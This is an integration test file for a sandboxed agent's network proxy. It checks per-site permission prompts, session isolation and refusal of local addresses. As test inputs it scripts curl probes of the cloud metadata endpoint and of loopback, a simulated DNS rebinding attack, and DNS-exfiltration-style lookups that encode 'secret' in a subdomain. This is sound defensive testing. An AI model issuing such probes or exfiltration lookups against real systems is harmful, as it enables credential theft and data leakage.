// The network proxy for the agent's commands (PLAN §4.5), end to end: the pinned dsh runs each command through
// Fieldbook's sandbox script under the real bwrap, with no network of its own, and the supervisor's proxy decides
// what it reaches. The "sites" are servers of the test's own on this computer (127.0.0.2 and on): a stand-in DNS gives
// their names addresses on the internet, which the proxy judges as such, and the test supervisor connects those
// addresses to the servers (serve.ts). Nothing here reaches the internet: an address the test did not map goes
// nowhere. Real loopback, link-local and LAN addresses are judged as they really are.
//
// Needs the integration settings (helpers.ts) and a bwrap that can make its sandbox here; skipped otherwise.
import { spawnSync } from 'node:child_process'
import { accessSync, constants, existsSync, readdirSync, readFileSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import type { Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { delimiter, join } from 'node:path'
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest'
import { findOrStartAgent } from '../../src/agent/client.ts'
import type { AgentConnection } from '../../src/agent/client.ts'
import { agentFiles } from '../../src/agent/files.ts'
import { writeInstall } from '../../src/agent/install.ts'
import { loadConfig, saveConfig } from '../../src/config.ts'
import type { CommandsNetwork } from '../../src/config.ts'
import { createSession, promptSession, sessionEvents, sessionState } from '../../src/gateway/api.ts'
import { GatewayClient } from '../../src/gateway/client.ts'
import { answerNetworkQuestion, forgetNetworkSite, networkQuestions, networkSites } from '../../src/proxy/client.ts'
import type { NetworkQuestion } from '../../src/proxy/policy.ts'
import { eventually, integrationSettings, makeHome, scripted, supervisorFor, testInstall } from './helpers.ts'
import type { TestHome } from './helpers.ts'

vi.setConfig({ testTimeout: 240_000, hookTimeout: 120_000 })

const settings = integrationSettings()

function usableBwrap(): string | undefined {
  if (process.platform !== 'linux') return undefined
  const bwrap = (process.env['PATH'] ?? '')
    .split(delimiter)
    .filter((folder) => folder !== '')
    .map((folder) => join(folder, 'bwrap'))
    .find((candidate) => {
      try {
        accessSync(candidate, constants.X_OK)
        return true
      } catch {
        return false
      }
    })
  if (bwrap === undefined) return undefined
  const probe = spawnSync(bwrap, ['--ro-bind', '/', '/', '--dev', '/dev', '--unshare-pid', '--proc', '/proc', '--unshare-net', '--', 'true'], { encoding: 'utf8', timeout: 10_000 })
  return probe.status === 0 ? bwrap : undefined
}

const BWRAP = usableBwrap()
const CURL = ['/usr/bin/curl', '/bin/curl'].find((path) => existsSync(path))
const SKIPPED = settings === undefined ? 'no integration settings' : BWRAP === undefined ? 'bwrap cannot make its sandbox here' : CURL === undefined ? 'curl is not installed' : undefined

// The sites, on this computer: what each answers says which it is.
const SITES = { allowed: '127.0.0.2', denied: '127.0.0.3', lan: '127.0.0.4', other: '127.0.0.5' } as const
// What the stand-in DNS gives each name: addresses on the internet for the sites, real ones for the rest.
const PUBLIC = { allowed: '93.184.216.34', denied: '93.184.216.35', other: '93.184.216.36', flip: '93.184.216.37' } as const
const DNS: Record<string, string[]> = {
  'allowed.test': [PUBLIC.allowed],
  'denied.test': [PUBLIC.denied],
  'other.test': [PUBLIC.other],
  'flip.test': [PUBLIC.flip],
  // On the person's network: allowed only by name, and then reached at the address the card showed.
  'nas.test': ['192.168.77.20'],
  // What the proxy never reaches, whatever is allowed.
  'metadata.test': ['169.254.169.254'],
  'loop.test': ['127.0.0.1'],
}
const CONNECT_TO: Record<string, string> = {
  [PUBLIC.allowed]: SITES.allowed,
  [PUBLIC.denied]: SITES.denied,
  [PUBLIC.other]: SITES.other,
  [PUBLIC.flip]: SITES.allowed,
  '192.168.77.20': SITES.lan,
}

describe.skipIf(SKIPPED !== undefined)(`the network proxy for commands, under the real bwrap with the pinned dsh${SKIPPED === undefined ? '' : ` (skipped: ${SKIPPED})`}`, () => {
  const servers: Server[] = []
  let port = 0
  const homes: TestHome[] = []
  const connections: AgentConnection[] = []
  const clients: GatewayClient[] = []

  beforeAll(async () => {
    // One port, on each of the sites' addresses: each answers with its name, and what it was asked.
    const first = createServer()
    await new Promise<void>((resolve, reject) => first.once('error', reject).listen(0, SITES.allowed, resolve))
    port = (first.address() as AddressInfo).port
    first.close()
    for (const [name, address] of Object.entries(SITES)) {
      const server = createServer((req, res) => {
        res.writeHead(200, { 'Content-Type': 'text/plain' })
        res.end(`site ${name} answers ${req.method ?? ''} ${req.url ?? ''} for ${req.headers.host ?? ''}\n`)
      })
      await new Promise<void>((resolve, reject) => server.once('error', reject).listen(port, address, resolve))
      servers.push(server)
    }
  })

  afterAll(async () => {
    await Promise.all(servers.map((server) => new Promise((resolve) => server.close(resolve))))
  })

  afterEach(async () => {
    for (const client of clients.splice(0)) client.close()
    for (const connection of connections.splice(0)) await connection.dispose()
    for (const home of homes.splice(0)) await home.remove()
  })

  /** A home with the sandbox script and this setting of the network, its agent started, signed in. */
  async function start(network: CommandsNetwork, { noClientMs }: { noClientMs?: number } = {}): Promise<{ home: TestHome; gw: GatewayClient; connection: AgentConnection; dnsFile: string }> {
    if (settings === undefined || BWRAP === undefined) throw new Error('unreachable: the suite is skipped')
    const home = await makeHome(settings)
    homes.push(home)
    await writeInstall(home.paths.installJson, await testInstall(settings, BWRAP))
    const config = await loadConfig(home.paths.configJson)
    if (config === undefined) throw new Error('no config.json')
    await saveConfig(home.paths.configJson, { ...config, options: { ...config.options, commandsNetwork: network } })
    const dnsFile = join(home.root, 'dns.json')
    writeFileSync(dnsFile, JSON.stringify(DNS))
    const connection = await findOrStartAgent(home.paths, { supervisor: supervisorFor(home, { network: { dnsFile, connectTo: CONNECT_TO, ...(noClientMs === undefined ? {} : { noClientMs }) } }), client: 'cli' })
    connections.push(connection)
    const gw = await GatewayClient.signIn(connection.launchUrl)
    clients.push(gw)
    return { home, gw, connection, dnsFile }
  }

  /** Run commands in a session, one tool call each, in one turn; their outputs, in order. */
  async function run(gw: GatewayClient, sessionId: string, commands: readonly string[]): Promise<string[]> {
    const calls = commands.map((command, index) => scripted('bash', { description: `Step ${index + 1}`, command, timeoutMs: 120_000 })).join(' ')
    const before = (await sessionEvents(gw, sessionId, { maxMessages: 400 })).events.filter((event) => event.type === 'tool/result').length
    await promptSession(gw, { sessionId, content: `Run these. ${calls}` })
    try {
      await eventually(async () => !(await sessionState(gw, sessionId)).running, 60_000, 'the turn to end')
    } catch (error) {
      const events = (await sessionEvents(gw, sessionId, { maxMessages: 400 })).events
      process.stderr.write(`EVENTS ${JSON.stringify(events.filter((event) => event.type !== "request/header").slice(-12).map((event) => [event.type, JSON.stringify(event.data).slice(0, 400)]))}\n`)
      throw error
    }
    const results = (await sessionEvents(gw, sessionId, { maxMessages: 400 })).events.filter((event) => event.type === 'tool/result').slice(before)
    return results.map((event) => JSON.stringify(event.data))
  }

  /** Answer each question the proxy asks with `decide`, until stopped; the questions asked, in order. */
  function answering(home: TestHome, decide: (question: NetworkQuestion) => boolean | undefined): { readonly asked: NetworkQuestion[]; stop: () => void } {
    const asked: NetworkQuestion[] = []
    let stopped = false
    const seen = new Set<string>()
    void (async () => {
      let version: number | undefined
      while (!stopped) {
        const found = await networkQuestions(home.paths, version, 2000).catch(() => undefined)
        if (found === undefined || found.mode === 'off') {
          await new Promise((resolve) => setTimeout(resolve, 200))
          continue
        }
        version = found.version
        for (const question of found.questions) {
          if (seen.has(question.id)) continue
          seen.add(question.id)
          asked.push(question)
          const allow = decide(question)
          if (allow !== undefined) await answerNetworkQuestion(home.paths, question.id, allow)
        }
      }
    })()
    return { asked, stop: () => (stopped = true) }
  }

  const curl = (...args: string[]): string => `${CURL ?? 'curl'} -sS --max-time 60 ${args.join(' ')}; echo " exit=$?"`

  it('asks per site: an allowed site answers over CONNECT and plain HTTP, a denied one is refused, and each is asked once per session', async () => {
    const { home, gw } = await start('per-site')
    const { sessionId } = await createSession(gw, { cwd: home.project })
    const answers = answering(home, (question) => question.host === 'allowed.test')
    const [connectAllowed, plainAllowed, again, denied, deniedAgain, environment, sockets] = await run(gw, sessionId, [
      // CONNECT, as HTTPS goes: curl tunnels plain HTTP through it with --proxytunnel.
      curl('--proxytunnel', `http://allowed.test:${port}/tunnel`),
      curl(`http://allowed.test:${port}/plain`),
      curl('--proxytunnel', `http://allowed.test:${port}/again`),
      curl('--proxytunnel', `http://denied.test:${port}/`),
      curl(`http://denied.test:${port}/`),
      'env | grep -i -E "^(https?|all|no)_proxy=|^NODE_USE_ENV_PROXY=" | sort',
      'ls -A /run; ls -A /tmp',
    ])
    answers.stop()
    expect(connectAllowed).toContain(`site allowed answers GET /tunnel for allowed.test:${port}`)
    expect(plainAllowed).toContain(`site allowed answers GET /plain for allowed.test:${port}`)
    expect(again).toContain('site allowed answers GET /again')
    expect(denied).toMatch(/CONNECT tunnel failed, response 403|Received HTTP code 403/)
    expect(deniedAgain).toContain('The person did not allow denied.test')
    expect(deniedAgain).not.toContain('site denied answers')
    // Asked once for each site: the CONNECT and the plain request go to different ports' sites (and the same port here).
    expect(answers.asked.map((question) => question.label).sort()).toEqual([`allowed.test:${port}`, `denied.test:${port}`])
    expect(answers.asked.every((question) => question.sessionId === sessionId && question.folder === home.project)).toBe(true)
    for (const line of ['HTTP_PROXY=http://127.0.0.1:3128', 'HTTPS_PROXY=http://127.0.0.1:3128', 'http_proxy=http://127.0.0.1:3128', 'NO_PROXY=localhost,127.0.0.1,::1', 'NODE_USE_ENV_PROXY=1']) expect(environment).toContain(line)
    // In /run, the session's socket of the proxy and nothing of the agent's: no agent.sock, no other session's.
    expect(sockets).toContain('fieldbook-proxy.sock')
    expect(sockets).not.toContain('agent.sock')
  })

  it('asks again about a site whose refusal the person forgot, and lets the next connection through once they allow it', async () => {
    const { home, gw } = await start('per-site')
    const { sessionId } = await createSession(gw, { cwd: home.project })
    // The person says no the first time, and yes when asked again.
    const answers = answering(home, (question) => question.host === 'other.test' && answers.asked.filter((asked) => asked.host === 'other.test').length > 1)
    const [refused] = await run(gw, sessionId, [curl(`http://other.test:${port}/first`)])
    expect(refused).toContain('The person did not allow other.test')
    expect(await networkSites(home.paths, sessionId)).toMatchObject([{ label: `other.test:${port}`, denied: true }])
    // Another session's answer, or one never given, is not there to forget.
    expect(await forgetNetworkSite(home.paths, 'session-none', { host: 'other.test', port })).toBe('gone')
    expect(await forgetNetworkSite(home.paths, sessionId, { host: 'other.test', port })).toBe('forgotten')
    expect(await networkSites(home.paths, sessionId)).toEqual([])
    const [allowed] = await run(gw, sessionId, [curl(`http://other.test:${port}/again`)])
    answers.stop()
    expect(allowed).toContain(`site other answers GET /again for other.test:${port}`)
    expect(answers.asked.map((question) => question.label)).toEqual([`other.test:${port}`, `other.test:${port}`])
  })

  it('refuses this computer, the sign-in port, link-local and metadata addresses and the local network by address, whatever is allowed, and a tool that ignores the proxy has no network', async () => {
    const { home, gw, connection } = await start('every-site')
    const { sessionId } = await createSession(gw, { cwd: home.project })
    const answers = answering(home, () => true)
    const signInPort = new URL(connection.launchUrl).port
    // Through the proxy even where NO_PROXY would send curl straight to this computer's own (empty) network.
    const VIA_PROXY = "--noproxy ''"
    const outputs = await run(gw, sessionId, [
      curl(VIA_PROXY, '--proxytunnel', `http://127.0.0.1:${signInPort}/`),
      curl(VIA_PROXY, '--proxytunnel', `http://localhost:${signInPort}/`),
      curl(VIA_PROXY, '--proxytunnel', `http://loop.test:${signInPort}/`),
      curl(VIA_PROXY, '-x', 'http://127.0.0.1:3128', `http://127.0.0.1:${signInPort}/`),
      curl(VIA_PROXY, '--proxytunnel', 'http://169.254.169.254/latest/meta-data/'),
      curl(VIA_PROXY, 'http://metadata.test/latest/meta-data/'),
      curl(VIA_PROXY, '--proxytunnel', `http://192.168.77.20:${port}/`),
      curl(VIA_PROXY, '--proxytunnel', 'http://[::1]:80/'),
      // Ignoring the proxy: no network at all, and it says so at once.
      curl('--noproxy', "'*'", `http://allowed.test:${port}/`),
      curl('--noproxy', "'*'", `http://127.0.0.1:${signInPort}/`),
      // The agent's control socket and the proxy's folder are not in sight.
      `ls ${home.paths.runDir} 2>&1; ls ${join(home.paths.dataDir, 'proxy')} 2>&1; echo listed`,
    ])
    answers.stop()
    for (const [index, output] of outputs.slice(0, 8).entries()) {
      expect(output, `command ${index + 1}: ${output}`).toMatch(/403|never reach|did not connect to/)
      expect(output, `command ${index + 1}`).not.toMatch(/site \w+ answers|<html|dsh/i)
    }
    expect(outputs[6]).toMatch(/403/)
    expect(outputs[8]).toMatch(/Could not resolve host|exit=6/)
    expect(outputs[9]).toMatch(/Failed to connect|Couldn't connect|exit=7/)
    expect(outputs[10]).not.toContain('agent.sock')
    expect(outputs[10]).not.toContain(sessionId)
    // Nothing of that was asked about: none of it is the person's to allow.
    expect(answers.asked).toEqual([])
  })

  it('lets every site on the internet through with Every site, and asks for a host on the local network by name, then reaches it at the address shown', async () => {
    const { home, gw } = await start('every-site')
    const { sessionId } = await createSession(gw, { cwd: home.project })
    const answers = answering(home, (question) => question.host === 'nas.test')
    const [other, nas] = await run(gw, sessionId, [curl('--proxytunnel', `http://other.test:${port}/x`), curl(`http://nas.test:${port}/y`)])
    answers.stop()
    expect(other).toContain('site other answers GET /x')
    expect(nas).toContain('site lan answers GET /y')
    expect(answers.asked).toHaveLength(1)
    expect(answers.asked[0]).toMatchObject({ host: 'nas.test', lan: true, addresses: ['192.168.77.20'] })
  })

  it('asks again, rather than goes there, when a name allowed on the internet leads to the local network, and refuses this computer, saying nothing of where (DNS rebinding)', async () => {
    const { home, gw, dnsFile } = await start('per-site')
    const { sessionId } = await createSession(gw, { cwd: home.project })
    // The person allows the name, and not the local network when asked about it.
    const answers = answering(home, (question) => !question.lan)
    const [before] = await run(gw, sessionId, [curl(`http://flip.test:${port}/before`)])
    expect(before).toContain('site allowed answers GET /before')
    writeFileSync(dnsFile, JSON.stringify({ ...DNS, 'flip.test': ['192.168.77.20'] }))
    const [rebound] = await run(gw, sessionId, [curl(`http://flip.test:${port}/after`)])
    // A new session, the same name, now this computer: refused once allowed, with nothing said of where it led.
    const other = await createSession(gw, { cwd: home.project })
    writeFileSync(dnsFile, JSON.stringify({ ...DNS, 'flip.test': ['127.0.0.1'] }))
    const [loopback] = await run(gw, other.sessionId, [curl('--proxytunnel', `http://flip.test:${port}/after`)])
    answers.stop()
    expect(rebound).toContain('The person did not allow flip.test')
    expect(rebound).not.toContain('site lan answers')
    expect(loopback).toMatch(/403/)
    expect(loopback).not.toMatch(/127\.0\.0\.1|this computer/)
    expect(answers.asked.map((question) => [question.sessionId === sessionId, question.lookedUp, question.lan, question.addresses])).toEqual([
      [true, false, false, []],
      [true, true, true, ['192.168.77.20']],
      [false, false, false, []],
    ])
  })

  it('looks up no name before the person allows it: a name nobody answered for, and one denied, never reach the resolver', async () => {
    const { home, gw, dnsFile } = await start('per-site', { noClientMs: 1500 })
    const { sessionId } = await createSession(gw, { cwd: home.project })
    // The stand-in DNS records each name it is asked (serve.ts writes them beside its table).
    const [nobody] = await run(gw, sessionId, [curl(`http://c2VjcmV0.exfil.test:${port}/`)])
    const answers = answering(home, () => false)
    const denied = await run(gw, sessionId, [curl(`http://secret.exfil.test:${port}/`), curl(`http://secret.exfil.test:${port}/`)])
    answers.stop()
    expect(nobody).toContain('Nobody was there to ask')
    for (const output of denied) expect(output).toContain('The person did not allow secret.exfil.test')
    expect(answers.asked).toHaveLength(1)
    const looked = existsSync(`${dnsFile}.looked`) ? readFileSync(`${dnsFile}.looked`, 'utf8') : ''
    expect(looked).not.toContain('exfil')
  })

  it("never lets one session use another's answers: each has its own socket, and its own questions", async () => {
    const { home, gw } = await start('per-site')
    const one = await createSession(gw, { cwd: home.project })
    const two = await createSession(gw, { cwd: home.project })
    const answers = answering(home, (question) => question.sessionId === one.sessionId)
    const [first] = await run(gw, one.sessionId, [curl(`http://allowed.test:${port}/one`)])
    const [second, mounted] = await run(gw, two.sessionId, [curl(`http://allowed.test:${port}/two`), 'ls -A /run'])
    answers.stop()
    expect(first).toContain('site allowed answers GET /one')
    expect(second).toContain('The person did not allow allowed.test')
    expect(mounted).toContain('fieldbook-proxy.sock')
    expect(answers.asked.map((question) => question.sessionId)).toEqual([one.sessionId, two.sessionId])
    // The sessions' sockets are in the data folder, one each, which no command sees.
    expect(readdirSync(join(home.paths.dataDir, 'proxy'))).toEqual(expect.arrayContaining([one.sessionId, two.sessionId]))
  })

  it('refuses, saying why, when nobody is there to ask, and asks again next time', async () => {
    const { home, gw } = await start('per-site', { noClientMs: 1500 })
    const { sessionId } = await createSession(gw, { cwd: home.project })
    const [nobody] = await run(gw, sessionId, [curl(`http://allowed.test:${port}/`)])
    expect(nobody).toContain('Nobody was there to ask whether allowed.test')
    const answers = answering(home, () => true)
    const [later] = await run(gw, sessionId, [curl(`http://allowed.test:${port}/later`)])
    answers.stop()
    expect(later).toContain('site allowed answers GET /later')
  })

  it('takes the network away entirely with Off, and gives no proxy', async () => {
    const { home, gw } = await start('ask')
    const { sessionId } = await createSession(gw, { cwd: home.project })
    const [off] = await run(gw, sessionId, [`${curl(`http://allowed.test:${port}/`)}; ls -A /run; env | grep -ci _proxy=http://127.0.0.1`])
    expect(off).not.toContain('site allowed answers')
    expect(off).not.toContain('fieldbook-proxy.sock')
    expect(readFileSync(agentFiles(home.paths).log, 'utf8')).not.toContain("commands reach the network through Fieldbook's proxy")
  })
})
